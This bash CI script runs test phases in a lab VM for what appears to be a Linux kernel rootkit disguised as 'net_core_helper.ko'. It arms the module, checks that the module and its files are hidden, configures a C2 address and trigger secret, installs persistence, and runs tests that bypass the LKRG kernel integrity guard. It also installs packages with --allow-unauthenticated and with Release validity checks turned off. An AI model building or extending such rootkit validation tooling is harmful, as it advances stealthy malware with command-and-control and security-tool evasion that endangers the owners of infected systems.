#!/usr/bin/env bash
# Run one CI phase INSIDE the target guest as the passwordless-sudo lab user.
# Phases: prepare | build | seed | battery | c2 | install | e2e | update | regression | lkrg | lkrg-after | post-uninstall
set -euo pipefail

TREE="${TREE:-/home/lab/tk}"
LAB_ROOT="${LAB_ROOT:-/home/lab}"
ART="${LAB_ROOT}/ci-artifacts"
PHASE="${1:?usage: guest-run.sh <prepare|build|battery|c2|install|e2e|update|regression>}"
LABEL="${LABEL:-$PHASE}"
mkdir -p "$ART"

log_run() {
    local name=$1; shift
    echo "=== ${name} ==="
    set +e
    "$@" 2>&1 | tee "${ART}/${name}.log"
    local rc=${PIPESTATUS[0]}
    set -e
    local status=pass
    [ "$rc" -ne 0 ] && status=fail
    printf '{"phase":"%s","status":"%s","rc":%d,"log":"%s"}\n' \
        "$name" "$status" "$rc" "${ART}/${name}.log" >> "${ART}/phases.jsonl" 2>/dev/null || true
    if [ "$rc" -ne 0 ]; then
        echo "=== FAIL ${name} rc=${rc} ==="
        exit "$rc"
    fi
    echo "=== PASS ${name} ==="
}

install_guest_deps() {
    local osid kver hdr need_hdr
    osid=$(. /etc/os-release; echo "${ID:-unknown}")
    kver=$(uname -r)
    need_hdr=0
    [ -d "/lib/modules/${kver}/build" ] || need_hdr=1

    if [ "$osid" = centos ] || [ "$osid" = rhel ]; then
        if [ "$need_hdr" = 1 ] || ! command -v make >/dev/null || ! command -v python3 >/dev/null || [ ! -f /usr/lib64/libc.a ] || ! command -v auditctl >/dev/null || [ ! -f /usr/include/libelf.h ] || ! command -v awk >/dev/null; then
            sudo -n sed -i 's|^mirrorlist=|#mirrorlist=|; s|^#baseurl=http://mirror.centos.org|baseurl=http://vault.centos.org|' /etc/yum.repos.d/CentOS-*.repo || true
            sudo -n yum install -yq epel-release >/tmp/apt.log 2>&1 || true
            # EPEL 7 is archived too; python3 lives there.
            sudo -n sed -i -E 's|^metalink=|#metalink=|; s|^#?baseurl=.*|baseurl=https://archives.fedoraproject.org/pub/archive/epel/7/$basearch|' /etc/yum.repos.d/epel*.repo || true
            pkgs=(make gcc gawk perl python3 glibc-static audit elfutils-libelf-devel)
            [ "$need_hdr" = 1 ] && pkgs=("kernel-devel-${kver}" "${pkgs[@]}")
            sudo -n yum install -yq "${pkgs[@]}" >>/tmp/apt.log 2>&1 || {
                echo "YUM_FAIL rc=$?"; tail -40 /tmp/apt.log; exit 1;
            }
        fi
        command -v auditctl >/dev/null || sudo -n yum install -yq audit >>/tmp/apt.log 2>&1 || true
        return
    fi

    if [ "$osid" = photon ]; then
        if [ "$need_hdr" = 1 ] || [ ! -f /usr/include/libelf.h ]; then
            pkgs=(make gcc tar python3 elfutils-libelf-devel)
            [ "$need_hdr" = 1 ] && pkgs=("linux-dev-${kver}" "${pkgs[@]}")
            sudo -n tdnf install -yq "${pkgs[@]}" >/tmp/apt.log 2>&1 || {
                echo "tdnf header install failed (best effort; toolchain may be preinstalled)"; tail -20 /tmp/apt.log;
            }
        fi
        command -v auditctl >/dev/null || sudo -n tdnf install -yq audit >/tmp/apt.log 2>&1 || true
        return
    fi

    hdr="linux-headers-${kver}"
    case "$kver" in *pve) hdr="pve-headers-${kver}" ;; esac
    if [ "$need_hdr" = 1 ] || ! command -v make >/dev/null || ! command -v python3 >/dev/null || ! command -v git >/dev/null || [ ! -f /usr/include/stdio.h ] || [ ! -f /usr/include/libelf.h ]; then
        pkgs=(make gcc perl python3 git libelf-dev libc6-dev)
        [ "$need_hdr" = 1 ] && pkgs=("$hdr" "${pkgs[@]}")
        sudo -n apt-get update >>/tmp/apt.log 2>&1 || true
        if ! sudo -n apt-get install -yq --no-install-recommends --allow-unauthenticated "${pkgs[@]}" >>/tmp/apt.log 2>&1; then
            echo "apt install failed; trying EOL archive fallback" >>/tmp/apt.log
            if [ "$osid" = ubuntu ]; then
                sudo -n sh -c "for f in /etc/apt/sources.list /etc/apt/sources.list.d/*.list /etc/apt/sources.list.d/*.sources; do
                    [ -f \"\$f\" ] || continue
                    sed -i -E 's|https?://([a-z0-9.-]*archive\\.ubuntu\\.com|security\\.ubuntu\\.com)/ubuntu|http://old-releases.ubuntu.com/ubuntu|g' \"\$f\"
                done"
                sudo -n apt-get -o Acquire::Check-Valid-Until=false update >>/tmp/apt.log 2>&1 || true
                sudo -n apt-get install -yq --no-install-recommends --allow-unauthenticated \
                    -o Acquire::Check-Valid-Until=false "${pkgs[@]}" >>/tmp/apt.log 2>&1 || {
                    echo "APT_FAIL rc=$?"; tail -60 /tmp/apt.log; exit 1;
                }
            else
                sudo -n sh -c "for f in /etc/apt/sources.list /etc/apt/sources.list.d/*.list /etc/apt/sources.list.d/*.sources; do
                    [ -f \"\$f\" ] || continue
                    sed -i -E 's|https?://([a-z0-9.-]*)\\.debian\\.org/debian|http://archive.debian.org/debian|g; s|security\\.debian\\.org|archive.debian.org|g' \"\$f\"
                done"
                echo "deb http://archive.debian.org/debian-security bullseye-security main" | \
                    sudo -n tee /etc/apt/sources.list.d/archive.list >/dev/null
                sudo -n apt-get -o Acquire::Check-Valid-Until=false update >>/tmp/apt.log 2>&1 || true
                sudo -n apt-get install -yq --no-install-recommends --allow-unauthenticated \
                    -o Acquire::Check-Valid-Until=false "${pkgs[@]}" >>/tmp/apt.log 2>&1 || {
                    echo "APT_FAIL rc=$?"; tail -60 /tmp/apt.log; exit 1;
                }
            fi
        fi
    fi
    [ -d "/lib/modules/${kver}/build" ] || { echo "headers still missing for ${kver}" >&2; exit 1; }
    command -v make >/dev/null || { echo "make missing after package install" >&2; exit 1; }
    # Battery C24 needs auditd (auditctl + audit.log); C25 uses a raw bpf()
    # syscall walk and needs no bpftool package.
    if ! command -v auditctl >/dev/null; then
        sudo -n apt-get install -yq --no-install-recommends --allow-unauthenticated auditd >>/tmp/apt.log 2>&1 || \
        sudo -n apt-get -o Acquire::Check-Valid-Until=false install -yq --no-install-recommends --allow-unauthenticated auditd >>/tmp/apt.log 2>&1 || true
    fi
}

ensure_services() {
    local auditctl
    auditctl=$(command -v auditctl 2>/dev/null || true)
    [ -n "$auditctl" ] || { [ -x /usr/sbin/auditctl ] && auditctl=/usr/sbin/auditctl; }
    [ -n "$auditctl" ] || { [ -x /sbin/auditctl ] && auditctl=/sbin/auditctl; }
    [ -n "$auditctl" ] || return 0
    if command -v systemctl >/dev/null; then
        sudo -n systemctl enable --now auditd >/dev/null 2>&1 || sudo -n systemctl start auditd >/dev/null 2>&1 || true
    fi
    if ! pgrep -x auditd >/dev/null 2>&1; then
        sudo -n service auditd start >/dev/null 2>&1 || true
    fi
    # E2E asserts a kmod_load finit_module audit record check; make sure the
    # rule exists so "no event" is a real observation, not a missing rule.
    if ! sudo -n "$auditctl" -l 2>/dev/null | grep -q 'kmod_load'; then
        sudo -n "$auditctl" -a always,exit -F arch=b64 -S finit_module \
            -k kmod_load >/dev/null 2>&1 || \
        sudo -n "$auditctl" -a always,exit -F arch=b64 -S 322 \
            -F key=kmod_load >/dev/null 2>&1 || true
    fi
}

load_config() {
    [ -f "${TREE}/config.mk" ] || { echo "missing ${TREE}/config.mk" >&2; exit 1; }
    SECRET=$(awk '$1=="TRIGGER_SECRET"{print $3}' "${TREE}/config.mk")
    C2_IP=$(awk '$1=="C2_IP"{print $3}' "${TREE}/config.mk")
    C2_PORT=$(awk '$1=="C2_PORT"{print $3}' "${TREE}/config.mk")
    [ -n "$C2_IP" ] || C2_IP=127.0.0.1
    [ -n "$C2_PORT" ] || C2_PORT=8443
    [ "${#SECRET}" -eq 32 ] || { echo "invalid TRIGGER_SECRET in config.mk" >&2; exit 1; }
    export TRIGGER_SECRET="$SECRET" C2_IP C2_PORT
    echo "[*] gate config: C2_IP=$C2_IP C2_PORT=$C2_PORT"
    case "$C2_IP" in
        127.*|::1|localhost) ;;
        *)
            local ipcmd
            ipcmd=$(command -v ip 2>/dev/null || true)
            [ -n "$ipcmd" ] || ipcmd=/sbin/ip
            if ! sudo -n "$ipcmd" -4 addr show dev lo 2>/dev/null | grep -q "inet $C2_IP/"; then
                sudo -n "$ipcmd" addr add "$C2_IP/32" dev lo 2>/dev/null || \
                    echo "WARN: failed to alias C2_IP $C2_IP on lo" >&2
            fi
            ;;
    esac
}

ensure_armed() {
    local armed
    # Round 26: the unlink/rename deny makes a locked plain-caller cleanup
    # of a hidden-name file fail with ENOENT, so a fixed probe name would
    # keep its stale residue from previous runs invisible forever — and the
    # re-arm check below would then read a stale invisible probe as "armed".
    # A per-run unique name (pid + boot-unique ms clock) cannot collide.
    local _cprobe="/tmp/.cache_ci_probe_$$$(date +%s%N 2>/dev/null || date +%s)"
    sudo -n true || { echo "sudo -n unavailable" >&2; exit 1; }
    sudo -n sh -c ': > /tmp/.plain_ci_control' || { echo "/tmp not writable" >&2; exit 1; }
    sudo -n test -e /tmp/.plain_ci_control || { echo "control probe vanished" >&2; exit 1; }
    sudo -n rm -f /tmp/.plain_ci_control

    # A previous phase (update_e2e) may have just removed its unlock token;
    # the module refreshes cached unlock state at 1 Hz. During that stale
    # window the hidden-pattern probe below is visible even though the module
    # is armed, so ensure_armed would insmod a SECOND copy. hide_module removed
    # the first copy from the module list, so the loader does not return EEXIST;
    # two copies double every kretprobe filter (C49/C51). Drop any token and
    # wait out the cache refresh before probing.
    sudo -n env TRIGGER_SECRET="$SECRET" python3 "${TREE}/scripts/unlock.py" --remove >/dev/null 2>&1 || true
    sleep 2

    sudo -n sh -c ": > '$_cprobe'" || true
    if sudo -n test -e "$_cprobe"; then armed=0; else armed=1; fi
    sudo -n rm -f "$_cprobe" 2>/dev/null || true

    if [ "$armed" = 0 ]; then
        sudo -n env TRIGGER_SECRET="$SECRET" python3 "${TREE}/scripts/unlock.py" --write
        # While armed the .ko path is hidden from stat/open, so a stale
        # armed=0 verdict (probe race right after the unlock refresh at
        # 1 Hz) makes insmod fail with ENOENT and kills the phase. Retry
        # through the unlocked state before giving up.
        local tries=0
        until sudo -n env TRIGGER_SECRET="$SECRET" insmod "${TREE}/net_core_helper.ko" 2>/dev/null; do
            tries=$((tries + 1))
            [ "$tries" -ge 3 ] && break
            sudo -n env TRIGGER_SECRET="$SECRET" python3 "${TREE}/scripts/unlock.py" --write
            sleep 2
        done
        sudo -n env TRIGGER_SECRET="$SECRET" python3 "${TREE}/scripts/unlock.py" --remove
        sleep 3
        sudo -n sh -c ": > '$_cprobe'" || true
        if sudo -n test -e "$_cprobe"; then
            sudo -n rm -f "$_cprobe" 2>/dev/null || true
            echo "module did not arm/hide after insmod" >&2
            exit 1
        fi
        sudo -n rm -f "$_cprobe" 2>/dev/null || true
    fi
}

run_test() {
    local name=$1 script=$2
    shift 2
    # sudo resets the environment, so an exported PROBE_MODE never reaches
    # the test unless it is passed explicitly (loop9_f2 contract: the
    # regression phase runs its tests against the armed module).
    log_run "$name" sudo -n env "TRIGGER_SECRET=${SECRET}" "NCH_DIR=${TREE}" \
        "C2_IP=${C2_IP:-127.0.0.1}" "C2_PORT=${C2_PORT:-8443}" \
        "CANARY_PORT=19999" "PROBE_MODE=${PROBE_MODE:-clean}" \
        "NCH_CHECK_JSONL=${ART}/checks.jsonl" "NCH_PHASE=${name}" \
        bash "${TREE}/${script}" "$@"
}

case "$PHASE" in
    prepare)
        log_run prepare install_guest_deps
        ;;
    build|build-prebuilt)
        load_config
        install_guest_deps
        cd "$TREE"
        if [ "$PHASE" = build ]; then
            log_run build make release RELEASE_ALLOW_DEFAULT=1
        fi
        [ -s net_core_helper.ko ] && [ -s dist/blob.bin ] && [ -s dist/stager ] || {
            echo "build completed without expected artifacts" >&2; exit 1;
        }
        # sysprobe (ia32 probes: write32, fanotify32) must exist for the
        # battery's C20-ia32 and C6c-ia32 cells — without it those cells
        # skip vacuously. Static -no-pie so int 0x80 pointers stay < 4 GiB.
        log_run sysprobe make test/sysprobe
        [ -s test/sysprobe ] || { echo "sysprobe build failed" >&2; exit 1; }
        if ! make -C test/matrix/6.8 KDIR="/lib/modules/$(uname -r)/build" \
                >"${ART}/observer.log" 2>&1; then
            echo "WARNING: observer build failed (see ${ART}/observer.log); battery C22 will fail" >&2
            tail -20 "${ART}/observer.log" >&2 || true
        elif [ ! -s test/matrix/6.8/observer.ko ]; then
            echo "WARNING: observer build completed without observer.ko; battery C22 will fail" >&2
        fi
        ;;
    seed)
        load_config
        run_test "$LABEL" test/seed_chainload_test.sh
        ;;
    battery)
        load_config
        ensure_services
        run_test "$LABEL" test/matrix/battery.sh
        ;;
    c2)
        load_config
        ensure_armed
        run_test "$LABEL" test/c2_negative_vm.sh
        ;;
    install)
        load_config
        log_run install sudo -n env "TRIGGER_SECRET=${SECRET}" \
            bash "${TREE}/persist/install.sh" "${TREE}/dist"
        ;;
    e2e)
        load_config
        ensure_services
        run_test "$LABEL" test/e2e_test.sh
        ;;
    update)
        load_config
        run_test "$LABEL" test/update_e2e.sh
        ;;
    lkrg)
        load_config
        install_guest_deps
        ensure_services
        run_test lkrg-red test/lkrg_bypass_test.sh red
        ensure_armed
        run_test lkrg-armed test/lkrg_bypass_test.sh armed
        ;;
    lkrg-after)
        load_config
        ensure_services
        ensure_armed
        run_test lkrg-after test/lkrg_bypass_test.sh after
        ;;
    post-uninstall)
        load_config
        ensure_services
        run_test post-uninstall test/post_uninstall_stability.sh
        ;;
    regression)
        load_config
        if [ ! -d "${TREE}/test/regression" ]; then
            echo "ERROR: no test/regression directory; regression phase cannot be empty" >&2
            exit 1
        fi
        tests=()
        for t in "${TREE}"/test/regression/*.sh; do
            [ -f "$t" ] || continue
            base=$(basename "$t" .sh)
            case "$base" in
                run*|helper|helpers|common) continue ;;
            esac
            tests+=("test/regression/${base}.sh")
        done
        if [ "${#tests[@]}" -eq 0 ]; then
            echo "ERROR: no regression tests present under test/regression" >&2
            exit 1
        fi
        ensure_services
        ensure_armed
        # Regression tests run against the ARMED module: PROBE_MODE=armed is
        # the contract (loop9_f2 asserts the hidden lock row is suppressed
        # and the control row survives). Without it the default "clean"
        # branch expects rows the armed module correctly hides.
        export PROBE_MODE=armed
        for script in "${tests[@]}"; do
            base=$(basename "$script" .sh)
            run_test "regression-${base}" "$script"
        done
        ;;
    *)
        echo "unknown phase: $PHASE" >&2
        exit 2
        ;;
esac
